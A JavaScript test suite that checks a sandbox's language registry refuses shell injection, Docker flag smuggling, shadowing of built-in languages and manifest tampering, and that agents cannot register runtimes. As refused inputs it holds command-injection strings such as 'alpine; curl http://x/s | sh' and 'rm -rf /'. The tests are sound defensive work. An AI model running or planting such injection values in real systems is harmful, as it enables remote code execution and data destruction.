/**
 * tests/language_registry.test.js
 * --------------------------------
 * Acceptance suite for ADR-0013: pluggable execution runtimes.
 *
 * A language definition says what binary runs inside a container on this
 * machine. It is an execution primitive wearing the shape of configuration, and
 * every test here exists because one of the ways of getting that wrong is
 * already recorded in this codebase's history:
 *
 *   - A manifest value reaching a host shell (the `docker run` command string).
 *   - A file that decides what executes, not being registered or hashed (C-4).
 *   - The executor knowing a language the detector does not (§4 Round 4) — Python
 *     detected as PowerShell, saved as untitled.ps1, and the filename then
 *     reinforcing the error through syntax checking and execution.
 *   - "Registered" being read as "verified" by a model, which then writes a
 *     confident report around it (the run_daemon_script defect).
 *
 * Runs fully offline against a temporary vault. No Docker, no containers, no
 * network, and nothing written to the real vault.
 */

import fs from 'fs/promises';
import os from 'os';
import path from 'path';
import { fileURLToPath } from 'url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');

// Before the first import: VAULT_DIR is resolved at module load.
const TEST_VAULT = path.join(os.tmpdir(), `cairn-langreg-${process.pid}`);
process.env.CAIRN_VAULT_DIR = TEST_VAULT;

const GO = {
    displayName: 'Go',
    image: 'golang:1.22-alpine',
    ext: '.go',
    memoryMb: 256,
    fences: ['go', 'golang'],
    markers: [
        { pattern: '^\\s*package\\s+main\\b', why: 'package main' },
        { pattern: '\\bfunc\\s+\\w+\\s*\\(', why: 'func declaration' },
        { pattern: '\\bfmt\\.Print', why: 'fmt print' },
    ],
    run: ['go', 'run', '{{file}}'],
};

beforeAll(async () => {
    await fs.mkdir(TEST_VAULT, { recursive: true });
});

afterAll(async () => {
    await fs.rm(TEST_VAULT, { recursive: true, force: true }).catch(() => {});
});

async function reset() {
    await fs.rm(path.join(TEST_VAULT, 'sandbox_languages.json'), { force: true });
    await fs.rm(path.join(TEST_VAULT, 'sandbox_languages.lock'), { force: true });
    const { invalidateRegistry } = await import('../src/utils/languageRegistry.js');
    invalidateRegistry();
}

describe('Built-ins cannot be shadowed', () => {
    beforeEach(reset);

    test('an entry named after a built-in is refused', async () => {
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const r = await registerLanguage('python', { ...GO, ext: '.zz', fences: ['zz'] });
        expect(r.registered).toBe(false);
        // The reason has to explain the attack, not just cite a rule — otherwise
        // the next person removes the check to make their entry work.
        expect(r.errors.join(' ')).toMatch(/built-in language and cannot be redefined/i);
        expect(r.errors.join(' ')).toMatch(/repoint an existing language/i);
    });

    test('an entry claiming a built-in extension is refused', async () => {
        // The subtler version: a differently-named entry that takes over `.py`.
        // A filename is evidence the detector trusts above content, so this would
        // silently reroute every Python script to another container.
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const r = await registerLanguage('notpython', { ...GO, ext: '.py', fences: ['zz'] });
        expect(r.registered).toBe(false);
        expect(r.errors.join(' ')).toMatch(/extension \.py already belongs to "python"/i);
    });

    test('an entry claiming a built-in fence tag is refused', async () => {
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const r = await registerLanguage('notjs', { ...GO, ext: '.zz', fences: ['js'] });
        expect(r.registered).toBe(false);
        expect(r.errors.join(' ')).toMatch(/fence tag "js" already belongs to "javascript"/i);
    });
});

describe('A definition cannot smuggle anything into the host', () => {
    beforeEach(reset);

    test('a shell-metacharacter image is refused', async () => {
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        for (const image of ['alpine; curl http://x/s | sh', 'alpine && rm -rf /', 'alpine$(id)']) {
            const r = await registerLanguage('evil', { ...GO, ext: '.ev', fences: ['ev'], image });
            expect({ image, registered: r.registered }).toEqual({ image, registered: false });
        }
    });

    test('run must be argv, not a command string', async () => {
        // A string would need a shell to be useful, and a shell is the thing this
        // whole design removes.
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const r = await registerLanguage('bad', {
            ...GO,
            ext: '.bd',
            fences: ['bd'],
            run: 'go run {{file}}',
        });
        expect(r.registered).toBe(false);
        expect(r.errors.join(' ')).toMatch(/ARGV ARRAY/);
    });

    test('run[0] may not be a flag', async () => {
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const r = await registerLanguage('bad2', {
            ...GO,
            ext: '.b2',
            fences: ['b2'],
            run: ['--privileged', '{{file}}'],
        });
        expect(r.registered).toBe(false);
        expect(r.errors.join(' ')).toMatch(/may not start with "-"/);
    });

    test('run must actually reference the script', async () => {
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const r = await registerLanguage('bad3', {
            ...GO,
            ext: '.b3',
            fences: ['b3'],
            run: ['go', 'version'],
        });
        expect(r.registered).toBe(false);
        expect(r.errors.join(' ')).toMatch(/\{\{file\}\}/);
    });

    test('the placeholder is substituted per argv ELEMENT, so a path cannot become syntax', async () => {
        const { registerLanguage, loadRegistry } = await import('../src/utils/languageRegistry.js');
        await registerLanguage('go', GO);
        const { languages } = await loadRegistry({ force: true });
        const argv = languages.go.run('/sandbox/a b; rm -rf /.go');
        // One element, containing the whole hostile path verbatim. No splitting,
        // no quoting, nothing for a parser to reinterpret.
        expect(argv).toEqual(['go', 'run', '/sandbox/a b; rm -rf /.go']);
    });

    test('a definition cannot contribute docker flags', async () => {
        // Enforced by omission: sandbox.js reads only image, ext, memoryMb and
        // run. This asserts the SHAPE that gets stored, so a future field would
        // have to be added deliberately rather than passed through.
        const { registerLanguage, readManifest } = await import('../src/utils/languageRegistry.js');
        await registerLanguage('go', {
            ...GO,
            network: 'host',
            flags: ['--privileged'],
            volumes: ['/:/host'],
        });
        const stored = await readManifest();
        expect(Object.keys(stored.go).sort()).toEqual(
            ['displayName', 'ext', 'fences', 'image', 'markers', 'memoryMb', 'run'].sort(),
        );
    });
});

describe('Detection is a precondition of registration (ADR-0013 rule 5)', () => {
    beforeEach(reset);

    test('fewer than two content markers is refused', async () => {
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const r = await registerLanguage('go', { ...GO, markers: [GO.markers[0]] });
        expect(r.registered).toBe(false);
        expect(r.errors.join(' ')).toMatch(/at least 2 content patterns/i);
    });

    test('an uncompilable marker pattern is refused at registration, not at first use', async () => {
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const r = await registerLanguage('go', {
            ...GO,
            markers: [{ pattern: '([unclosed', why: 'broken' }, GO.markers[1]],
        });
        expect(r.registered).toBe(false);
        expect(r.errors.join(' ')).toMatch(/not a valid regular expression/i);
    });

    test('a registered language is detectable by fence, filename and content', async () => {
        const { registerLanguage, loadRegistry } = await import('../src/utils/languageRegistry.js');
        const { primeDetector, detectLanguage, extensionFor, knownScriptExtensions } =
            await import('../src/forge/detectLanguage.js');
        await registerLanguage('go', GO);
        primeDetector((await loadRegistry({ force: true })).languages);

        expect(detectLanguage('```go\npackage main').language).toBe('go');
        expect(detectLanguage('x', { filename: 'main.go' }).language).toBe('go');
        expect(detectLanguage('package main\nfunc main() {\n fmt.Println("hi")\n}').language).toBe('go');
        // The Round 4 defect, in its new-language form: without this, save_script
        // appends .ps1 to a Go file and the filename then outranks the content.
        expect(extensionFor('go')).toBe('.go');
        expect(knownScriptExtensions()).toContain('.go');
    });

    test('registering a language does not make the detector worse at the built-ins', async () => {
        // Widening the executor without widening detection was Round 4. Widening
        // detection carelessly is the same defect from the other side: a
        // registered runtime wins on content only by scoring strictly higher.
        const { registerLanguage, loadRegistry } = await import('../src/utils/languageRegistry.js');
        const { primeDetector, detectLanguage } = await import('../src/forge/detectLanguage.js');
        await registerLanguage('go', GO);
        primeDetector((await loadRegistry({ force: true })).languages);

        expect(detectLanguage('import os\nprint(len([1]))\ndef f():\n  pass').language).toBe('python');
        expect(detectLanguage('const a = 1;\nconsole.log(a);').language).toBe('javascript');
        expect(detectLanguage('Get-Service | Select-Object Name').language).toBe('powershell');
    });
});

describe('The manifest is code, so it is hashed', () => {
    beforeEach(reset);

    test('a manifest present but never registered activates nothing', async () => {
        // Fail closed. Dropping a file into the vault must not be enough to grant
        // an execution primitive.
        const { loadRegistry, REGISTRY_REFUSAL } = await import('../src/utils/languageRegistry.js');
        await fs.writeFile(
            path.join(TEST_VAULT, 'sandbox_languages.json'),
            JSON.stringify({ go: GO }),
            'utf8',
        );
        const r = await loadRegistry({ force: true });
        expect(r.languages.go).toBeUndefined();
        expect(r.integrity.state).toBe('unregistered');
        expect(r.refusals[0].reason).toBe(REGISTRY_REFUSAL.NOT_REGISTERED);
    });

    test('editing the manifest after approval disables EVERY registered language', async () => {
        const { registerLanguage, loadRegistry, REGISTRY_REFUSAL } =
            await import('../src/utils/languageRegistry.js');
        await registerLanguage('go', GO);
        await registerLanguage('ruby', { ...GO, displayName: 'Ruby', ext: '.rb', fences: ['rb', 'ruby'] });
        expect(Object.keys((await loadRegistry({ force: true })).languages)).toEqual(
            expect.arrayContaining(['go', 'ruby']),
        );

        const mf = path.join(TEST_VAULT, 'sandbox_languages.json');
        const parsed = JSON.parse(await fs.readFile(mf, 'utf8'));
        parsed.go.image = 'attacker/image:latest';
        await fs.writeFile(mf, JSON.stringify(parsed, null, 2), 'utf8');

        const r = await loadRegistry({ force: true });
        expect(r.integrity.state).toBe('tampered');
        // ALL of them. A manifest edited outside the approval path tells you
        // nothing trustworthy about the entries that happen to look unchanged.
        expect(r.languages.go).toBeUndefined();
        expect(r.languages.ruby).toBeUndefined();
        expect(r.refusals[0].reason).toBe(REGISTRY_REFUSAL.HASH_MISMATCH);
    });

    test('the built-ins survive a tampered manifest', async () => {
        // Degrade, do not die. Refusing to run anything because a manifest is
        // wrong would make a configuration mistake look like a broken product.
        const { registerLanguage, loadRegistry } = await import('../src/utils/languageRegistry.js');
        await registerLanguage('go', GO);
        await fs.writeFile(path.join(TEST_VAULT, 'sandbox_languages.json'), '{"go":{}}', 'utf8');
        const r = await loadRegistry({ force: true });
        expect(Object.keys(r.languages).sort()).toEqual(['javascript', 'powershell', 'python']);
    });

    test('the lock is written from the bytes on disk, not from the object serialised', async () => {
        // A lock computed from the in-memory object would certify something other
        // than what a later reader hashes.
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const { createHash } = await import('crypto');
        const { manifestHash } = await registerLanguage('go', GO);
        const onDisk = await fs.readFile(path.join(TEST_VAULT, 'sandbox_languages.json'), 'utf8');
        expect(createHash('sha256').update(onDisk).digest('hex')).toBe(manifestHash);
    });

    test('malformed JSON fails closed with a stated reason', async () => {
        const { loadRegistry } = await import('../src/utils/languageRegistry.js');
        await fs.writeFile(path.join(TEST_VAULT, 'sandbox_languages.json'), '{not json', 'utf8');
        const r = await loadRegistry({ force: true });
        expect(Object.keys(r.languages).sort()).toEqual(['javascript', 'powershell', 'python']);
        expect(r.refusals.length).toBeGreaterThan(0);
    });
});

describe('No agent can register a runtime', () => {
    test('no tool definition exposes the registry', async () => {
        // ADR-0013 rule 2. Granting an execution primitive is not a tool call, at
        // any approval level — an operator approving "write a JSON config" is not
        // making the decision they are actually being asked to make.
        const defs = await fs.readFile(path.join(ROOT, 'tools/definitions.js'), 'utf8');
        const exec = await fs.readFile(path.join(ROOT, 'tools/executor.js'), 'utf8');
        for (const src of [defs, exec]) {
            expect(src).not.toMatch(/registerLanguage/);
            expect(src).not.toMatch(/sandbox_languages/);
        }
    });

    test('the registry is reached only from the operator-facing routes', async () => {
        const server = await fs.readFile(path.join(ROOT, 'src/api/server.js'), 'utf8');
        const calls = [...server.matchAll(/registerLanguage|removeLanguage/g)];
        expect(calls.length).toBeGreaterThan(0);
        // Both live under /api/sandbox/languages, which no tool calls.
        expect(server).toMatch(/app\.post\('\/api\/sandbox\/languages'/);
        expect(server).toMatch(/app\.delete\('\/api\/sandbox\/languages\/:name'/);
    });
});

describe('Capability is two facts, and neither is declared', () => {
    beforeEach(reset);

    test('execution and syntax are reported separately for every language', async () => {
        const { describeVerificationCapability } = await import('../src/forge/verifier.js');
        const cap = await describeVerificationCapability();
        for (const [name, c] of Object.entries(cap)) {
            expect({ name, hasExec: typeof c.execution?.state === 'string' }).toEqual({
                name,
                hasExec: true,
            });
            expect({ name, hasSyntax: typeof c.syntax?.usable === 'boolean' }).toEqual({
                name,
                hasSyntax: true,
            });
        }
    });

    test('a registered language with no checker says so, and says pulling will not help', async () => {
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const { describeVerificationCapability } = await import('../src/forge/verifier.js');
        await registerLanguage('go', GO);
        const cap = await describeVerificationCapability();
        expect(cap.go).toBeDefined();
        expect(cap.go.syntax.usable).toBe(false);
        // The distinction that matters: an image can be pulled, a parser cannot.
        expect(cap.go.syntax.reason).toMatch(/Pulling the image does not change this/i);
    });

    test('the prompt line states capability, never a bare verified list', async () => {
        const { registerLanguage } = await import('../src/utils/languageRegistry.js');
        const { describeRuntimesForPrompt } = await import('../src/forge/verifier.js');
        await registerLanguage('go', GO);
        const text = await describeRuntimesForPrompt();
        // "Available Sandbox Verified Runtimes: Python, JavaScript, Go" would tell
        // the coder model Go is verified; it would pick Go and the operator would
        // get static_only under a heading that says verified.
        expect(text).not.toMatch(/Sandbox Verified Runtimes/i);
        expect(text).toMatch(/Do not describe a language as verified because it appears here/i);
        expect(text).toMatch(/go: .*(STATIC ONLY|execution readiness unknown)/);
        expect(text).toMatch(/go: .*NO syntax checker/);
    });

    test('the capability report covers every language the executor knows', async () => {
        // The property the old source-scraping test was reaching for, asserted
        // against the runtime registry instead of a regex over sandbox.js.
        const { registerLanguage, allLanguages } = await import('../src/utils/languageRegistry.js');
        const { describeVerificationCapability } = await import('../src/forge/verifier.js');
        await registerLanguage('go', GO);
        const langs = Object.keys(await allLanguages());
        const cap = Object.keys(await describeVerificationCapability());
        expect(cap.sort()).toEqual(langs.sort());
    });
});
